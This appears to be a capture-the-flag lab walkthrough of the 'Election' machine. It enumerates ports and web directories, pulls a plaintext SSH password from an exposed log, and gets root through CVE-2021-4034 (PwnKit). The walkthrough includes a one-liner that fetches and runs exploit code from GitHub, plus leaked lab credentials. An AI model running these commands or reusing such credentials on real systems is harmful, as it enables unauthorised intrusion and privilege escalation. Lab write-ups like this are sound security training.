We start by enumerating the IP using NMAP to see what ports are open and any potentially vulnerable services running. Out output is the following

```
Starting Nmap 7.991 ( https://nmap.org ) at 2026-11-25 10:39 -0600  
Nmap scan report for 192.168.158.211  
Host is up (0.054s latency).  
Not shown: 65533 closed tcp ports (conn-refused)  
PORT   STATE SERVICE VERSION  
22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)  
| ssh-hostkey:    
|   2048 20:d1:ed:84:cc:68:a5:a7:86:f0:da:b8:92:3f:d9:67 (RSA)  
|   256 78:89:b3:a2:75:12:76:92:2a:f9:8d:27:c1:08:a7:b9 (ECDSA)  
|_  256 b8:f4:d6:61:cf:16:90:c5:07:18:99:b0:7c:70:fd:c0 (ED25519)  
80/tcp open  http    Apache httpd 2.4.29 ((Ubuntu))  
|_http-title: Apache2 Ubuntu Default Page: It works  
|_http-server-header: Apache/2.4.29 (Ubuntu)  
Device type: general purpose  
Running: Linux 5.X  
OS CPE: cpe:/o:linux:linux_kernel:5  
OS details: Linux 5.0 - 5.14  
Network Distance: 4 hops  
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel  
  
TRACEROUTE (using proto 1/icmp)  
HOP RTT      ADDRESS  
1   52.28 ms 192.168.45.1  
2   52.11 ms 192.168.45.254  
3   54.30 ms 192.168.251.1  
4   54.42 ms 192.168.158.211  
  
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .  
Nmap done: 1 IP address (1 host up) scanned in 43.39 seconds
```

We see port 80(HTTP) and port 22(SSH) are open, which checks out to the lab description provided. Let's start with port 80, and see what we get when trying to visit the home page.
<img width="750" height="1040" alt="Screenshot 2026-12-03 at 9 03 04 AM" src="https://github.com/user-attachments/assets/234e1947-bd54-44c4-808d-4ca67172c22a" />

Doesn't seem like there's anything here, but let's make sure by running the gobuster command with a big endpoint text file: `gobuster dir -w /usr/share/wordlists/dirb/big.txt -u http://IP/` 

```
===============================================================  
Gobuster v3.8.2  
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)  
===============================================================  
[+] Url:                     http://IP/  
[+] Method:                  GET  
[+] Threads:                 10  
[+] Wordlist:                /usr/share/wordlists/dirb/big.txt  
[+] Negative Status codes:   404  
[+] User Agent:              gobuster/3.8.2  
[+] Timeout:                 10s  
===============================================================  
Starting gobuster in directory enumeration mode  
===============================================================  
.htpasswd            (Status: 403) [Size: 280]  
.htaccess            (Status: 403) [Size: 280]  
election             (Status: 301) [Size: 321] [--> http://IP/election/]  
javascript           (Status: 301) [Size: 323] [--> http://IP/javascript/]  
phpmyadmin           (Status: 301) [Size: 323] [--> http://IP/phpmyadmin/]  
robots.txt           (Status: 200) [Size: 30]  
server-status        (Status: 403) [Size: 280]  
Progress: 20469 / 20469 (100.00%)  
===============================================================  
Finished  
===============================================================
```

Looks like we found a `robots.txt` file alongside some other interesting endpoints. Let's go see what's there. In the `robots.txt`file we see a few endpoints.

```
admin
wordpress
user
election
```

We'll come back to these, but for now let's take a look at the `election` endpoint

<img width="1184" height="703" alt="Screenshot 2026-12-03 at 8 59 45 AM" src="https://github.com/user-attachments/assets/f4cc5563-1ea0-44bd-aa17-c5cad147d161" />

Looks like a simple voting system. Let's try entering `admin1` at the bottom of the page and see what happens

<img width="1183" height="1072" alt="Screenshot 2026-12-03 at 9 04 59 AM" src="https://github.com/user-attachments/assets/baf023b2-4b5e-4a4c-af53-18d0d74ca92d" />

Since that didn't work, let's try running `gobuster` on the `/election/` endpoint and see if we can discover anything else: `gobuster dir -w /usr/share/wordlists/dirb/big.txt -u http://IP/election'

```
===============================================================  
Gobuster v3.8.2  
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)  
===============================================================  
[+] Url:                     http://192.168.158.211/election  
[+] Method:                  GET  
[+] Threads:                 10  
[+] Wordlist:                /usr/share/wordlists/dirb/big.txt  
[+] Negative Status codes:   404  
[+] User Agent:              gobuster/3.8.2  
[+] Timeout:                 10s  
===============================================================  
Starting gobuster in directory enumeration mode  
===============================================================  
.htpasswd            (Status: 403) [Size: 280]  
.htaccess            (Status: 403) [Size: 280]  
admin                (Status: 301) [Size: 327] [--> http://IP/election/admin/]  
data                 (Status: 301) [Size: 326] [--> http://IP/election/data/]  
js                   (Status: 301) [Size: 324] [--> http://IP/election/js/]  
languages            (Status: 301) [Size: 331] [--> http://IP/election/languages/]  
lib                  (Status: 301) [Size: 325] [--> http://IP/election/lib/]  
media                (Status: 301) [Size: 327] [--> http://IP/election/media/]  
themes               (Status: 301) [Size: 328] [--> http://IP/election/themes/]  
Progress: 20469 / 20469 (100.00%)  
===============================================================  
Finished  
===============================================================
```

Looks like we found some interesting stuff. Let's take a look at the admin page.

<img width="399" height="386" alt="Screenshot 2026-12-03 at 9 08 18 AM" src="https://github.com/user-attachments/assets/e549850e-2c05-4b4a-8f76-e42010c3aeb2" />

Let's try inputting some things on the admin page.

<img width="1183" height="1060" alt="Screenshot 2026-12-03 at 9 10 56 AM" src="https://github.com/user-attachments/assets/f84dc7df-6e28-470e-9603-ba869bbf3235" />

Hmmm, no dice, and the requests don't really reveal anything interesting.We've identified in the previous gobuster query that the admin endpoint is a directory. Let's try running another scan there.

```
===============================================================  
Gobuster v3.8.2  
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)  
===============================================================  
[+] Url:                     http://192.168.239.211/election/admin  
[+] Method:                  GET  
[+] Threads:                 10  
[+] Wordlist:                /usr/share/wordlists/dirb/big.txt  
[+] Negative Status codes:   404  
[+] User Agent:              gobuster/3.8.2  
[+] Timeout:                 10s  
===============================================================  
Starting gobuster in directory enumeration mode  
===============================================================  
.htpasswd            (Status: 403) [Size: 280]  
.htaccess            (Status: 403) [Size: 280]  
ajax                 (Status: 301) [Size: 332] [--> http://192.168.239.211/election/admin/ajax/]  
components           (Status: 301) [Size: 338] [--> http://192.168.239.211/election/admin/components/]  
css                  (Status: 301) [Size: 331] [--> http://192.168.239.211/election/admin/css/]  
img                  (Status: 301) [Size: 331] [--> http://192.168.239.211/election/admin/img/]  
inc                  (Status: 301) [Size: 331] [--> http://192.168.239.211/election/admin/inc/]  
js                   (Status: 301) [Size: 330] [--> http://192.168.239.211/election/admin/js/]  
logs                 (Status: 301) [Size: 332] [--> http://192.168.239.211/election/admin/logs/]  
plugins              (Status: 301) [Size: 335] [--> http://192.168.239.211/election/admin/plugins/]  
Progress: 20469 / 20469 (100.00%)  
===============================================================  
Finished  
===============================================================
```

There's a `log` endpoint we can look at.

<img width="386" height="202" alt="Screenshot 2026-12-03 at 9 19 57 AM" src="https://github.com/user-attachments/assets/93017064-5274-4e79-ad11-0ddba6b78422" />

Hm, system.log file. Let's take a look at that:

```
[2020-01-01 00:00:00] Assigned Password for the user love: P@$$w0rd@123
[2020-04-03 00:13:53] Love added candidate 'Love'.
[2020-04-08 19:26:34] Love has been logged in from Unknown IP on Firefox (Linux).
```

Now this is interesting. A set of credentials with a confirmation that there was a successful login. Let's try using these as SSH credentials. 

<img width="874" height="447" alt="Screenshot 2026-12-03 at 9 22 06 AM" src="https://github.com/user-attachments/assets/219f51f0-a1ef-455f-99fa-9e27b2d32010" />

Bingo! We're in on SSH. Now, we know we're suppose to look for a vulnerable SUID binary. Let's start looking by using the command: `find / -perm -4000 -type f -user root 2>/dev/null`

```
    199     24 -rwsr-xr-x   1 root     root        22528 Jun 28  2019 /usr/bin/arping  
     950     60 -rwsr-xr-x   1 root     root        59640 Mar 23  2019 /usr/bin/passwd  
    1056     24 -rwsr-xr-x   1 root     root        22520 Mar 27  2019 /usr/bin/pkexec  
    1443     20 -rwsr-xr-x   1 root     root        18448 Jun 28  2019 /usr/bin/traceroute6.iputils  
     892     40 -rwsr-xr-x   1 root     root        40344 Mar 23  2019 /usr/bin/newgrp  
     275     44 -rwsr-xr-x   1 root     root        44528 Mar 23  2019 /usr/bin/chsh  
     273     76 -rwsr-xr-x   1 root     root        76496 Mar 23  2019 /usr/bin/chfn  
     530     76 -rwsr-xr-x   1 root     root        75824 Mar 23  2019 /usr/bin/gpasswd  
    5281    148 -rwsr-xr-x   1 root     root       149080 Jan 31  2020 /usr/bin/sudo  
    3127    376 -rwsr-xr--   1 root     dip        382696 Feb 11  2020 /usr/sbin/pppd  
  396554   6172 -rwsr-xr-x   1 root     root      6319088 Nov 29  2017 /usr/local/Serv-U/Serv-U  
    6947     16 -rwsr-xr-x   1 root     root        14328 Mar 27  2019 /usr/lib/policykit-1/polkit-agent-helper-1  
    2605     12 -rwsr-xr-x   1 root     root        10232 Mar 28  2017 /usr/lib/eject/dmcrypt-get-device  
    6907    428 -rwsr-xr-x   1 root     root       436552 Mar  4  2019 /usr/lib/openssh/ssh-keysign  
    2304     44 -rwsr-xr--   1 root     messagebus    42992 Jun 10  2019 /usr/lib/dbus-1.0/dbus-daemon-launch-helper  
     277     12 -rwsr-sr-x   1 root     root          10232 Dec 18  2019 /usr/lib/xorg/Xorg.wrap  
  262203     32 -rwsr-xr-x   1 root     root          30800 Aug 11  2016 /bin/fusermount  
  262276     64 -rwsr-xr-x   1 root     root          64424 Jun 28  2019 /bin/ping  
  262201     28 -rwsr-xr-x   1 root     root          26696 Mar  5  2020 /bin/umount  
  262188     44 -rwsr-xr-x   1 root     root          43088 Mar  5  2020 /bin/mount  
  262304     44 -rwsr-xr-x   1 root     root          44664 Mar 23  2019 /bin/su  
      66     40 -rwsr-xr-x   1 root     root          40152 Aug 23  2019 /snap/core/7917/bin/mount  
      80     44 -rwsr-xr-x   1 root     root          44168 May  8  2014 /snap/core/7917/bin/ping  
      81     44 -rwsr-xr-x   1 root     root          44680 May  8  2014 /snap/core/7917/bin/ping6  
      98     40 -rwsr-xr-x   1 root     root          40128 Mar 25  2019 /snap/core/7917/bin/su  
     116     27 -rwsr-xr-x   1 root     root          27608 Aug 23  2019 /snap/core/7917/bin/umount  
    2657     71 -rwsr-xr-x   1 root     root          71824 Mar 25  2019 /snap/core/7917/usr/bin/chfn  
    2659     40 -rwsr-xr-x   1 root     root          40432 Mar 25  2019 /snap/core/7917/usr/bin/chsh  
    2735     74 -rwsr-xr-x   1 root     root          75304 Mar 25  2019 /snap/core/7917/usr/bin/gpasswd  
    2827     39 -rwsr-xr-x   1 root     root          39904 Mar 25  2019 /snap/core/7917/usr/bin/newgrp  
    2840     53 -rwsr-xr-x   1 root     root          54256 Mar 25  2019 /snap/core/7917/usr/bin/passwd  
    2950    134 -rwsr-xr-x   1 root     root         136808 Jun 11  2019 /snap/core/7917/usr/bin/sudo  
    3049     42 -rwsr-xr--   1 root     systemd-resolve    42992 Jun 11  2019 /snap/core/7917/usr/lib/dbus-1.0/dbus-daemon-launch-helper  
    3419    419 -rwsr-xr-x   1 root     root              428240 Mar  4  2019 /snap/core/7917/usr/lib/openssh/ssh-keysign  
    6454    105 -rwsr-sr-x   1 root     root              106696 Oct  1  2019 /snap/core/7917/usr/lib/snapd/snap-confine  
    7628    386 -rwsr-xr--   1 root     dip               394984 Jun 12  2018 /snap/core/7917/usr/sbin/pppd  
      66     40 -rwsr-xr-x   1 root     root               40152 May 16  2019 /snap/core/7270/bin/mount  
      80     44 -rwsr-xr-x   1 root     root               44168 May  8  2014 /snap/core/7270/bin/ping  
      81     44 -rwsr-xr-x   1 root     root               44680 May  8  2014 /snap/core/7270/bin/ping6  
      98     40 -rwsr-xr-x   1 root     root               40128 Mar 25  2019 /snap/core/7270/bin/su  
     116     27 -rwsr-xr-x   1 root     root               27608 May 16  2019 /snap/core/7270/bin/umount  
    2657     71 -rwsr-xr-x   1 root     root               71824 Mar 25  2019 /snap/core/7270/usr/bin/chfn  
    2659     40 -rwsr-xr-x   1 root     root               40432 Mar 25  2019 /snap/core/7270/usr/bin/chsh  
    2735     74 -rwsr-xr-x   1 root     root               75304 Mar 25  2019 /snap/core/7270/usr/bin/gpasswd  
    2827     39 -rwsr-xr-x   1 root     root               39904 Mar 25  2019 /snap/core/7270/usr/bin/newgrp  
    2840     53 -rwsr-xr-x   1 root     root               54256 Mar 25  2019 /snap/core/7270/usr/bin/passwd  
    2950    134 -rwsr-xr-x   1 root     root              136808 Jun 11  2019 /snap/core/7270/usr/bin/sudo  
    3049     42 -rwsr-xr--   1 root     systemd-resolve    42992 Jun 11  2019 /snap/core/7270/usr/lib/dbus-1.0/dbus-daemon-launch-helper  
    3419    419 -rwsr-xr-x   1 root     root              428240 Mar  4  2019 /snap/core/7270/usr/lib/openssh/ssh-keysign  
    6452    101 -rwsr-sr-x   1 root     root              102600 Jun 21  2019 /snap/core/7270/usr/lib/snapd/snap-confine  
    7622    386 -rwsr-xr--   1 root     dip               394984 Jun 12  2018 /snap/core/7270/usr/sbin/pppd  
      55     43 -rwsr-xr-x   1 root     root               43088 Oct 16  2018 /snap/core18/1066/bin/mount  
      64     63 -rwsr-xr-x   1 root     root               64424 Mar 10  2017 /snap/core18/1066/bin/ping  
      80     44 -rwsr-xr-x   1 root     root               44664 Mar 23  2019 /snap/core18/1066/bin/su  
      98     27 -rwsr-xr-x   1 root     root               26696 Oct 16  2018 /snap/core18/1066/bin/umount  
    1720     75 -rwsr-xr-x   1 root     root               76496 Mar 23  2019 /snap/core18/1066/usr/bin/chfn  
    1722     44 -rwsr-xr-x   1 root     root               44528 Mar 23  2019 /snap/core18/1066/usr/bin/chsh  
    1772     75 -rwsr-xr-x   1 root     root               75824 Mar 23  2019 /snap/core18/1066/usr/bin/gpasswd  
    1836     40 -rwsr-xr-x   1 root     root               40344 Mar 23  2019 /snap/core18/1066/usr/bin/newgrp  
    1848     59 -rwsr-xr-x   1 root     root               59640 Mar 23  2019 /snap/core18/1066/usr/bin/passwd  
    1939    146 -rwsr-xr-x   1 root     root              149080 Jan 18  2018 /snap/core18/1066/usr/bin/sudo  
    2026     42 -rwsr-xr--   1 root     systemd-resolve    42992 Jun 10  2019 /snap/core18/1066/usr/lib/dbus-1.0/dbus-daemon-launch-helper  
    2334    427 -rwsr-xr-x   1 root     root              436552 Mar  4  2019 /snap/core18/1066/usr/lib/openssh/ssh-keysign  
      55     43 -rwsr-xr-x   1 root     root               43088 Aug 23  2019 /snap/core18/1223/bin/mount  
      64     63 -rwsr-xr-x   1 root     root               64424 Jun 28  2019 /snap/core18/1223/bin/ping  
      80     44 -rwsr-xr-x   1 root     root               44664 Mar 23  2019 /snap/core18/1223/bin/su  
      98     27 -rwsr-xr-x   1 root     root               26696 Aug 23  2019 /snap/core18/1223/bin/umount  
    1730     75 -rwsr-xr-x   1 root     root               76496 Mar 23  2019 /snap/core18/1223/usr/bin/chfn  
    1732     44 -rwsr-xr-x   1 root     root               44528 Mar 23  2019 /snap/core18/1223/usr/bin/chsh  
    1782     75 -rwsr-xr-x   1 root     root               75824 Mar 23  2019 /snap/core18/1223/usr/bin/gpasswd  
    1846     40 -rwsr-xr-x   1 root     root               40344 Mar 23  2019 /snap/core18/1223/usr/bin/newgrp  
    1858     59 -rwsr-xr-x   1 root     root               59640 Mar 23  2019 /snap/core18/1223/usr/bin/passwd  
    1949    146 -rwsr-xr-x   1 root     root              149080 Jan 18  2018 /snap/core18/1223/usr/bin/sudo  
    2036     42 -rwsr-xr--   1 root     systemd-resolve    42992 Jun 10  2019 /snap/core18/1223/usr/lib/dbus-1.0/dbus-daemon-launch-helper  
    2344    427 -rwsr-xr-x   1 root     root              436552 Mar  4  2019 /snap/core18/1223/usr/lib/openssh/ssh-keysign
```

We've got a couple possible exploit paths and an interesting Serv-U local SUID we could try. Let's start with `passwd` first since it's on gtfobins as a privesc option. 

```
love@election:~$ echo -e 'x\nx' | passwd  
Changing password for love.  
(current) UNIX password: passwd: Authentication token manipulation error  
passwd: password unchanged
```

No dice on this one. Let's try the pkexec option before digging into Serv-U. First let's check the version:

```
love@election:~$ pkexec --version  
pkexec version 0.105
```

When looking at the version, we do see it's vulnerable to CVE-2021-4034 as a privilege escalation path. Let's user the one-liner command from: https://github.com/berdav/CVE-2021-4034 to see if we can get a root shell.

```
love@election:~$ eval "$(curl -s https://raw.githubusercontent.com/berdav/CVE-2021-4034/main/cve-2021-4034.sh)"  
cc -Wall --shared -fPIC -o pwnkit.so pwnkit.c  
cc -Wall    cve-2021-4034.c   -o cve-2021-4034  
echo "module UTF-8// PWNKIT// pwnkit 1" > gconv-modules  
mkdir -p GCONV_PATH=.  
cp -f /bin/true GCONV_PATH=./pwnkit.so:.  
# ls  
Desktop   Documents   Downloads  'GCONV_PATH=.'   Makefile   Music   Pictures   Public   Templates   Videos   cve-2021-4034   cve-2021-4034.c   gconv-modules   local.txt   pwnkit.c   pwnkit.so  
# whoami  
root
```
PWNED! Now we just need to get the flags on the `/root` directory `proof.txt` and the `/home/love/local.txt`
